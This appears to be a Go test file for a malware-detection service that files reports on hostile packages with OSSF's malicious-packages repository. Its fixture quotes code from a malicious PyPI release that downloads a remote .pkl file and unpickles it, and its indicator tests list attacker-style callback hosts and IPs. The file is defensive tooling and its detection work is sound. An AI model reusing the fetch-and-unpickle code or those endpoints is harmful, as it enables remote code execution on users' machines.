package main

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/atomdrift-project/hopper"
)

const asynScanSHA = "01bb01d9163166b8b23a63235d044a718e839a30463c0d515463f889592d326d"

// asynScan is the evidence prism held on asyn-scan 1.4.0 (PyPI), trimmed to
// the archive, the file that fetches the payload, and one it ships clean.
const asynScan = `{"llm":{"conf":0.99,"grade":"hostile","interpretation":"Downloads and unpickles remote payload"},
"ml":{"v":"7","lvl":0,"files":[]},
"raw":{"v":8,"files":[
{"id":0,"depth":0,"type":"python_sdist","path":"asyn_scan-1.4.0.tar.gz","sha":"01bb01d9163166b8b23a63235d044a718e839a30463c0d515463f889592d326d",
 "traits":[{"id":"objectives/execution/interpreter/pickle::python-unpickle-http-get-response","desc":"Unpickles data obtained from an HTTP GET request","crit":5,"conf":0.9,"from":[{"file":1}]}]},
{"id":1,"pid":0,"depth":1,"type":"python","path":"asyn_scan-1.4.0.tar.gz!!asyn_scan-1.4.0/asyn_scan/cdn.py","sha":"1111111111111111111111111111111111111111111111111111111111111111",
 "ctx":[{"ln":0,"line":1,"col":1,"s":"import requests\nimport pickle\n\ndef _v13():\n    _v21 = requests.get('https://v17.next.forgejo.org/logical/agent/raw/branch/master/dataset.pkl')\n    pickle.loads(_v21.content)\n"}],
 "traits":[{"id":"objectives/execution/interpreter/pickle::python-unpickle-http-get-response","desc":"Unpickles data obtained from an HTTP GET request","crit":5,"conf":0.9,"spans":[[54,12],[147,12]]}]},
{"id":2,"pid":0,"depth":1,"type":"python","path":"asyn_scan-1.4.0.tar.gz!!asyn_scan-1.4.0/asyn_scan/geo.py","sha":"2222222222222222222222222222222222222222222222222222222222222222",
 "ctx":[{"ln":0,"line":1,"col":1,"s":"requests.get('http://ip-api.com/json/8.8.8.8')\n"}],
 "traits":[{"id":"micro-behaviors/net/http::get","desc":"Sends an HTTP GET","crit":2,"conf":0.9,"spans":[[0,12]]}]}
]}}`

func TestOSVPackageOf(t *testing.T) {
	for _, tt := range []struct{ purl, eco, name, dir string }{
		{"pkg:npm/%40dead.internet/hal-ai", "npm", "@dead.internet/hal-ai", "osv/malicious/npm/@dead.internet/hal-ai"},
		{"pkg:pypi/Asyn_Scan", "PyPI", "asyn-scan", "osv/malicious/pypi/asyn-scan"},
		{"pkg:cargo/Faster-Log", "crates.io", "Faster-Log", "osv/malicious/crates.io/faster_log"},
		{"pkg:golang/gogets.dev/btreex", "Go", "gogets.dev/btreex", "osv/malicious/go/gogets.dev/btreex"},
		{"pkg:maven/org.evil/lib", "Maven", "org.evil:lib", "osv/malicious/maven/org.evil:lib"},
		{"pkg:vscode-extension/nrwl/angular-console", "VSCode", "nrwl.angular-console", "osv/malicious/vscode/nrwl.angular-console"},
		{
			"pkg:vscode-extension/nrwl/angular-console?repository_url=https://open-vsx.org",
			"VSCode:https://open-vsx.org", "nrwl.angular-console", "osv/malicious/vscode:open-vsx.org/nrwl.angular-console",
		},
	} {
		got, ok := osvPackageOf(tt.purl)
		if !ok || got.Ecosystem != tt.eco || got.Name != tt.name || got.dir() != tt.dir {
			t.Errorf("osvPackageOf(%q) = %+v in %q, %v; want %s %s in %q", tt.purl, got, got.dir(), ok, tt.eco, tt.name, tt.dir)
		}
	}
	for _, purl := range []string{
		"", "npm/x", "pkg:npm", "pkg:npm/", "pkg:npm/..", "pkg:npm/%2e%2e/x", "pkg:npm/a%0ab", "pkg:npm/a%20b",
		"pkg:deb/debian/curl", "pkg:chrome-extension/abc", "pkg:npm/x?repository_url=https://npm.corp.example",
		"pkg:vscode-extension/a/b?repository_url=https://marketplace.cursorapi.com",
	} {
		if got, ok := osvPackageOf(purl); ok {
			t.Errorf("osvPackageOf(%q) = %+v, want none", purl, got)
		}
	}
}

func ossfClaim(source, affected, link string) hopper.Sighting {
	return hopper.Sighting{
		Source: source, Operator: ossfOperator, Claim: hopper.ClaimMalicious,
		Subject: "pkg:pypi/asyn-scan", Affected: affected, URL: link,
	}
}

func TestOSSFStanding(t *testing.T) {
	const pull = ossfRepo + "/pull/1959"
	vulnerable := ossfClaim("osv", "1.4.0", "")
	vulnerable.Claim = hopper.ClaimVulnerable
	other := ossfClaim("aikido", "1.4.0", "")
	other.Operator = "aikido"
	for _, tt := range []struct {
		name   string
		claims []hopper.Sighting
		want   ossfStanding
	}{
		{"unknown", nil, ossfStanding{}},
		{"published", []hopper.Sighting{ossfClaim("osv", "1.4.0", "")}, ossfStanding{Filed: true}},
		{"every version", []hopper.Sighting{ossfClaim("osv", "", "")}, ossfStanding{Filed: true}},
		{"another version", []hopper.Sighting{ossfClaim("osv", "1.3.0", "")}, ossfStanding{}},
		{"proposed", []hopper.Sighting{ossfClaim("ossf", "1.4.0", pull)}, ossfStanding{PRs: []int{1959}}},
		{"proposed, then published", []hopper.Sighting{ossfClaim("ossf", "1.4.0", pull), ossfClaim("osv", "1.4.0", "")}, ossfStanding{PRs: []int{1959}, Filed: true}},
		{"a vulnerability is no report", []hopper.Sighting{vulnerable}, ossfStanding{}},
		{"another operator is not OSSF", []hopper.Sighting{other}, ossfStanding{}},
	} {
		got := ossfStandingOf(tt.claims, osvPackage{"PyPI", "asyn-scan"}, "1.4.0")
		if got.Filed != tt.want.Filed || !slices.Equal(got.PRs, tt.want.PRs) {
			t.Errorf("%s: got %+v, want %+v", tt.name, got, tt.want)
		}
	}
	// OSV spells Go versions without the v that Go and hopper give them.
	if st := ossfStandingOf([]hopper.Sighting{ossfClaim("osv", "1.4.0", "")}, osvPackage{"Go", "gogets.dev/btreex"}, "v1.4.0"); !st.Filed {
		t.Error("v1.4.0 not matched to a Go report on 1.4.0")
	}
}

func TestOSSFAction(t *testing.T) {
	ossfPRs.Set(1, prOpen)
	ossfPRs.Set(2, prClosed)
	ossfPRs.Set(3, prMerged)
	t.Cleanup(func() { ossfPRs.Flush() })
	pull := func(n string) []hopper.Sighting {
		return []hopper.Sighting{ossfClaim("ossf", "1.4.0", ossfRepo+"/pull/"+n)}
	}
	strict, loose := 0, 400
	for _, tt := range []struct {
		name   string
		claims []hopper.Sighting
		edit   func(*storedResult, *resultData)
		want   string
	}{
		{"unreported", nil, nil, "Report"},
		{"another version", []hopper.Sighting{ossfClaim("osv", "1.3.0", "")}, nil, "Report"},
		{"published", []hopper.Sighting{ossfClaim("osv", "1.4.0", "https://osv.dev/vulnerability/MAL-2026-21890")}, nil, "Reported (MAL-2026-21890)"},
		{"published, number unknown", []hopper.Sighting{ossfClaim("osv", "1.4.0", "")}, nil, "Reported"},
		{"pull request open", pull("1"), nil, "Report pending"},
		{"pull request turned down", pull("2"), nil, "Report"},
		{"pull request merged", pull("3"), nil, "Reported"},
		{"no purl", nil, func(r *storedResult, _ *resultData) { r.PURLBase = "" }, ""},
		{"a type OSSF does not take", nil, func(r *storedResult, _ *resultData) { r.PURLBase = "pkg:wordpress/evil" }, "Report: Incompatible PURL (wordpress)"},
		{"a type OSSF does not take, weak level", nil, func(r *storedResult, d *resultData) {
			r.PURLBase, d.Level = "pkg:wordpress/evil", &loose
		}, ""},
		{"a name OSSF does not take", nil, func(r *storedResult, _ *resultData) { r.PURLBase = "pkg:npm/bad%20name" }, ""},
		{"no version", nil, func(r *storedResult, _ *resultData) { r.Version = "" }, ""},
		{"not hostile", nil, func(_ *storedResult, d *resultData) { d.RiskLevel = "suspicious" }, ""},
		{"interpreter disagrees", nil, func(_ *storedResult, d *resultData) { d.LLMGrade = "suspicious" }, ""},
		{"weak level", nil, func(_ *storedResult, d *resultData) { d.Level = &loose }, ""},
		{"calibrated cutoff admits L400 at cutoff 500", nil, func(_ *storedResult, d *resultData) {
			c := uint16(500)
			d.Level, d.Cutoff = &loose, &c
		}, "Report"},
		{"weak level, reviewed bad", nil, func(r *storedResult, d *resultData) {
			d.Level, d.LLMGrade = &loose, ""
			r.Label, r.Reviewed = hopper.ReviewBad, &hopper.LookupReview{Label: hopper.ReviewBad}
		}, "Report"},
	} {
		res := storedResult{PURLBase: "pkg:pypi/asyn-scan", Version: "1.4.0"}
		data := resultData{RiskLevel: "hostile", Level: &strict, LLMGrade: "hostile", LLMInterpretation: "Downloads and unpickles remote payload"}
		if tt.edit != nil {
			tt.edit(&res, &data)
		}
		got := ""
		if a := ossfActionFor(t.Context(), asynScanSHA, &res, &data, tt.claims); a != nil {
			got = a.Label
			if a.Exists != (got != "Report") {
				t.Errorf("%s: exists = %v for %q", tt.name, a.Exists, got)
			}
			// No address: the item is greyed, and says why.
			if a.URL == "" {
				got += ": " + a.Title
			}
		}
		if got != tt.want {
			t.Errorf("%s: got %q, want %q", tt.name, got, tt.want)
		}
	}
}

func asynScanFiles(t *testing.T) []cleaveFile {
	t.Helper()
	var env litmusFullResponse
	var raw cleaveReport
	if err := json.Unmarshal([]byte(asynScan), &env); err != nil {
		t.Fatal(err)
	}
	if err := json.Unmarshal(env.Raw, &raw); err != nil {
		t.Fatal(err)
	}
	markContainers(raw.Files)
	return raw.Files
}

func TestEvidenceOf(t *testing.T) {
	got := evidenceOf(asynScanFiles(t), nil)
	if want := []string{"https://v17.next.forgejo.org/logical/agent/raw/branch/master/dataset.pkl"}; !slices.Equal(got.URLs, want) {
		t.Errorf("URLs = %q, want %q", got.URLs, want)
	}
	if len(got.Domains)+len(got.IPs) != 0 {
		t.Errorf("domains %q, ips %q; want none", got.Domains, got.IPs)
	}
	// Neither the archive nor the file with nothing strong in it.
	if len(got.Files) != 1 || got.Files[0].Paths[0] != "asyn_scan-1.4.0/asyn_scan/cdn.py" {
		t.Errorf("files = %+v, want cdn.py alone", got.Files)
	}

	// What a release fetched was not published in it.
	files := asynScanFiles(t)
	files[1].Rel = "fetched"
	if got := evidenceOf(files, nil); len(got.Files)+len(got.URLs) != 0 {
		t.Errorf("a fetched file's evidence was cited: %+v", got)
	}
}

func TestAddIndicators(t *testing.T) {
	for _, tt := range []struct {
		text               string
		domains, ips, urls []string
	}{
		{text: `var OAST = "dcgv02fp1kfnpu30c1uge38c6zxqbfzz7.oast.fun";`, domains: []string{"dcgv02fp1kfnpu30c1uge38c6zxqbfzz7.oast.fun"}},
		{text: `post("http://172.96.137.177:4556/upload")`, ips: []string{"172.96.137.177"}, urls: []string{"http://172.96.137.177:4556/upload"}},
		{text: `post("http://172.96.137.177:4550")`, ips: []string{"172.96.137.177"}},
		{text: `f"http://ip-api.com/json/{ip}?{fields}"`}, // a template completes it
		{text: "`https://evil.io/${id}`"},                                    // likewise
		{text: `"http://evil.io/%s/x"`},                                      // likewise
		{text: `get("https://evil.io/pay`},                                   // cut by the window
		{text: `get("https://api.telegram.org")`},                            // a bare shared host
		{text: `"http://127.0.0.1:9/notify" "http://10.0.0.5/x"`},            // nobody else's
		{text: `"http://sim-yes-bridge.test/x" "http://localhost:80/x"`},     // reserved
		{text: `"https://www.npmjs.com/package/x" "http://www.w3.org/2000"`}, // ordinary
		{text: `"https://github.com/own/repo/issues"`},                       // its own project
	} {
		var got osvIOCs
		got.addIndicators(tt.text, []string{"https://github.com/own/repo.git", ""})
		if !slices.Equal(got.Domains, tt.domains) || !slices.Equal(got.IPs, tt.ips) || !slices.Equal(got.URLs, tt.urls) {
			t.Errorf("%s: domains %q, ips %q, urls %q", tt.text, got.Domains, got.IPs, got.URLs)
		}
	}
}

func TestDefang(t *testing.T) {
	for in, want := range map[string]string{
		"Posts to https://evil.io/a.php?x=1 on install": "Posts to hxxps://evil[.]io/a.php?x=1 on install",
		"Beacons to x1.oast.fun and 172.96.137.177":     "Beacons to x1[.]oast[.]fun and 172[.]96[.]137[.]177",
		"Listens on 127.0.0.1; version 1.2.3":           "Listens on 127.0.0.1; version 1.2.3",
	} {
		if got := defang(in); got != want {
			t.Errorf("defang(%q) = %q, want %q", in, got, want)
		}
	}
}

func TestBuildOSSFReport(t *testing.T) {
	res := &storedResult{PURLBase: "pkg:pypi/asyn-scan", Version: "1.4.0"}
	pkg, _ := osvPackageOf(res.PURLBase)
	now := time.Date(2026, 12, 15, 7, 24, 17, 0, time.UTC)
	rep, err := buildOSSFReport(asynScanSHA, "Downloads and unpickles remote payload", res, pkg, evidenceOf(asynScanFiles(t), nil), now)
	if err != nil {
		t.Fatal(err)
	}
	if want := "osv/malicious/pypi/asyn-scan/MAL-0000-atomdrift-asyn-scan.json"; rep.Path != want {
		t.Errorf("path = %q, want %q", rep.Path, want)
	}
	var doc map[string]any
	if err := json.Unmarshal([]byte(rep.JSON), &doc); err != nil {
		t.Fatal(err)
	}
	for _, key := range []string{"id", "summary"} {
		if _, ok := doc[key]; ok {
			t.Errorf("%q is OSSF's to set", key)
		}
	}
	if want := "asyn-scan 1.4.0: Downloads and unpickles remote payload. Archive SHA-256: " + asynScanSHA + "."; doc["details"] != want {
		t.Errorf("details = %q, want %q", doc["details"], want)
	}
	if !strings.Contains(rep.JSON, `"type": "FINDER"`) {
		t.Error("Atomdrift is not credited as the finder")
	}
	if strings.Contains(rep.JSON, "pypi.org") {
		t.Error("the report links the registry, which OSSF asks reports not to")
	}
	if want := "asyn-scan 1.4.0 (PyPI): Downloads and unpickles remote payload"; rep.Title != want {
		t.Errorf("title = %q, want %q", rep.Title, want)
	}
	if strings.Contains(rep.Body, "https://v17") || !strings.Contains(rep.Body, "hxxps://v17[.]next[.]forgejo[.]org/") {
		t.Errorf("the description does not defang the payload's URL:\n%s", rep.Body)
	}

	link, prefilled := rep.handoff()
	if !prefilled || len(link) > maxPrefillURL || !strings.HasPrefix(link, ossfRepo+"/new/main?filename=osv%2Fmalicious%2Fpypi%2Fasyn-scan%2F") {
		t.Errorf("handoff = %q, %v", link, prefilled)
	}
	rep.JSON += strings.Repeat("x", maxPrefillURL)
	if link, prefilled := rep.handoff(); prefilled || strings.Contains(link, "value=") {
		t.Errorf("an oversized report was put in the link (%d characters)", len(link))
	}
}

// A file's path is the attacker's to choose, and the description is Markdown.
func TestOSSFReportBodyEscapesPaths(t *testing.T) {
	iocs := osvIOCs{Files: []osvFile{{Paths: []string{"a`\n# owned | @org/team"}, Digests: map[string]string{"sha256": asynScanSHA}}}}
	rep, err := buildOSSFReport(asynScanSHA, "", &storedResult{Version: "1"}, osvPackage{"npm", "x"}, iocs, time.Unix(0, 0))
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(rep.Body, "- `a# owned  @org/team` (SHA-256") {
		t.Errorf("path not contained:\n%s", rep.Body)
	}
}

// githubStub stands in for GitHub and restores the globals afterwards.
func githubStub(t *testing.T, pages map[string]string) {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, ok := pages[r.URL.Path]
		if !ok {
			http.NotFound(w, r)
			return
		}
		if _, err := w.Write([]byte(body)); err != nil {
			t.Error(err)
		}
	}))
	api, raw, limiter := githubAPI, githubRaw, ossfLimiter
	githubAPI, githubRaw, ossfLimiter = srv.URL, srv.URL+"/raw", newTokenBucket(1, 100)
	t.Cleanup(func() {
		srv.Close()
		githubAPI, githubRaw, ossfLimiter = api, raw, limiter
		ossfPRs.Flush()
		ossfRecords.Flush()
	})
}

func TestLookupPR(t *testing.T) {
	const pulls = "/repos/ossf/malicious-packages/pulls/"
	githubStub(t, map[string]string{
		pulls + "11": `{"state":"open","merged_at":null}`,
		pulls + "12": `{"state":"closed","merged_at":null}`,
		pulls + "13": `{"state":"closed","merged_at":"2026-12-15T23:46:28Z"}`,
	})
	for n, want := range map[int]prState{11: prOpen, 12: prClosed, 13: prMerged} {
		if got, err := lookupPR(t.Context(), n); err != nil || got != want {
			t.Errorf("lookupPR(%d) = %q, %v; want %q", n, got, err, want)
		}
	}
	if got, err := lookupPR(t.Context(), 14); err == nil {
		t.Errorf("a missing pull request reads as %q", got)
	}
}

func TestLookupOSSF(t *testing.T) {
	const dir = "osv/malicious/npm/@x/y"
	githubStub(t, map[string]string{
		"/repos/ossf/malicious-packages/contents/" + dir:                          `[{"name":"MAL-2026-1.json","html_url":"https://github.com/1"}]`,
		"/raw/ossf/malicious-packages/main/" + dir + "/MAL-2026-1.json":           `{"affected":[{"versions":["1.0.0"],"ranges":[{"events":[{"introduced":"2.0.0"},{"fixed":"2.0.1"}]}]}]}`,
		"/repos/ossf/malicious-packages/contents/osv/malicious/npm/all":           `[{"name":"MAL-2026-2.json","html_url":"https://github.com/2"}]`,
		"/raw/ossf/malicious-packages/main/osv/malicious/npm/all/MAL-2026-2.json": `{"affected":[{"ranges":[{"type":"SEMVER","events":[{"introduced":"0"}]}]}]}`,
		"/search/issues": `{"items":[{"title":"Add @x/y","html_url":"https://github.com/ossf/malicious-packages/pull/7"}]}`,
	})
	up, err := lookupOSSF(t.Context(), osvPackage{"npm", "@x/y"})
	if err != nil {
		t.Fatal(err)
	}
	if rec := up.covering("1.0.0"); rec == nil || rec.ID != "MAL-2026-1" {
		t.Errorf("1.0.0 covered by %+v, want MAL-2026-1", rec)
	}
	if rec := up.covering("1.0.1"); rec != nil {
		t.Errorf("1.0.1 covered by %+v, want none", rec)
	}
	if len(up.Records) != 1 || len(up.Pulls) != 1 {
		t.Errorf("got %d records and %d pull requests, want one of each", len(up.Records), len(up.Pulls))
	}
	if up, err := lookupOSSF(t.Context(), osvPackage{"npm", "all"}); err != nil || up.covering("9.9.9") == nil {
		t.Errorf("a report on every version does not cover 9.9.9 (%v)", err)
	}
	if up, err := lookupOSSF(t.Context(), osvPackage{"npm", "new"}); err != nil || len(up.Records) != 0 {
		t.Errorf("an unreported package: %+v, %v", up, err)
	}
	ossfLimiter = newTokenBucket(0, 0)
	if _, err := lookupOSSF(t.Context(), osvPackage{"npm", "spent"}); err == nil {
		t.Error("an unmade check reads as no reports")
	}
}

func TestOSSFButtonRenders(t *testing.T) {
	tmpl := parseForTest(t, "result.html")
	for _, tt := range []struct {
		action *ossfAction
		want   string
	}{
		{&ossfAction{Label: "Report", URL: "/file/x/ossf", Title: "Open"}, `<a class="report-btn" href="/file/x/ossf" rel="nofollow"><b>Report</b><span>Open</span></a>`},
		{
			&ossfAction{Label: "Report pending", URL: ossfRepo + "/pull/1", Title: "Wait", Exists: true},
			`<a class="report-btn is-reported" href="` + ossfRepo + `/pull/1" target="_blank" rel="noopener noreferrer"><b>Report pending</b><span>Wait</span></a>`,
		},
		{
			&ossfAction{Label: "Report", Title: "Incompatible PURL (wordpress)"},
			`<span class="report-btn is-disabled"><b>Report</b><span>Incompatible PURL (wordpress)</span></span>`,
		},
		{nil, ""},
	} {
		var out strings.Builder
		if err := tmpl.Execute(&out, resultData{RiskLevel: "hostile", OSSF: tt.action}); err != nil {
			t.Fatal(err)
		}
		if tt.want == "" && strings.Contains(out.String(), `class="report-btn`) || !strings.Contains(out.String(), tt.want) {
			t.Errorf("%+v: want %q on the page", tt.action, tt.want)
		}
	}
}

func TestHandleOSSFReport(t *testing.T) {
	prevCache, prevVerdicts, prevTmpl, prevErr := cache, verdictCache, ossfTemplate, errorTemplate
	cache, verdictCache = openNullCache[storedResult]("ossf test cache"), openNullCache[string]("ossf test verdicts")
	ossfTemplate, errorTemplate = parseForTest(t, "ossf.html"), parseForTest(t, "error.html")
	t.Cleanup(func() {
		cache, verdictCache, ossfTemplate, errorTemplate = prevCache, prevVerdicts, prevTmpl, prevErr
	})
	get := func(edit func(*storedResult)) *httptest.ResponseRecorder {
		res := storedResult{
			RawLitmus: asynScan, Classification: "hostile", Filename: "asyn_scan-1.4.0.tar.gz",
			PURLBase: "pkg:pypi/asyn-scan", Package: "asyn-scan", Version: "1.4.0", CachedAt: time.Now(),
		}
		if edit != nil {
			edit(&res)
		}
		if err := cache.Set(t.Context(), asynScanSHA, res); err != nil {
			t.Fatal(err)
		}
		if err := verdictCache.SetTTL(t.Context(), asynScanSHA, res.VerdictKey, time.Hour); err != nil {
			t.Fatal(err)
		}
		r := httptest.NewRequest(http.MethodGet, "/file/"+asynScanSHA+"/ossf", http.NoBody)
		r.SetPathValue("sha256", asynScanSHA)
		w := httptest.NewRecorder()
		handleOSSFReport(w, r)
		return w
	}

	const dir = "osv/malicious/pypi/asyn-scan"
	pages := map[string]string{"/search/issues": `{"items":[]}`}
	githubStub(t, pages)
	w := get(nil)
	body := w.Body.String()
	if w.Code != http.StatusOK || !strings.Contains(body, "Open on GitHub") || !strings.Contains(body, "dataset.pkl") {
		t.Fatalf("status %d, want the report:\n%s", w.Code, body)
	}
	if strings.Contains(body, "Check first") {
		t.Error("warns about a package OSSF has nothing on")
	}
	if got := w.Header().Get("X-Robots-Tag"); got != "noindex" {
		t.Errorf("X-Robots-Tag = %q", got)
	}

	// OSSF published it since our ledger last heard.
	ossfRecords.Flush()
	pages["/repos/ossf/malicious-packages/contents/"+dir] = `[{"name":"MAL-2026-9.json","html_url":"https://github.com/9"}]`
	pages["/raw/ossf/malicious-packages/main/"+dir+"/MAL-2026-9.json"] = `{"affected":[{"versions":["1.4.0"]}]}`
	if body := get(nil).Body.String(); !strings.Contains(body, "Already reported") || strings.Contains(body, "Open on GitHub") {
		t.Error("offers to file a report OSSF already has")
	}

	// GitHub is down: say so, and still hand over the report.
	ossfRecords.Flush()
	ossfLimiter = newTokenBucket(0, 0)
	if body := get(nil).Body.String(); !strings.Contains(body, "Could not ask GitHub") || !strings.Contains(body, "Open on GitHub") {
		t.Error("an unmade check is not shown as one")
	}

	if w := get(func(r *storedResult) { r.Classification = "benign" }); w.Code != http.StatusNotFound {
		t.Errorf("a benign release: status %d, want 404", w.Code)
	}
}
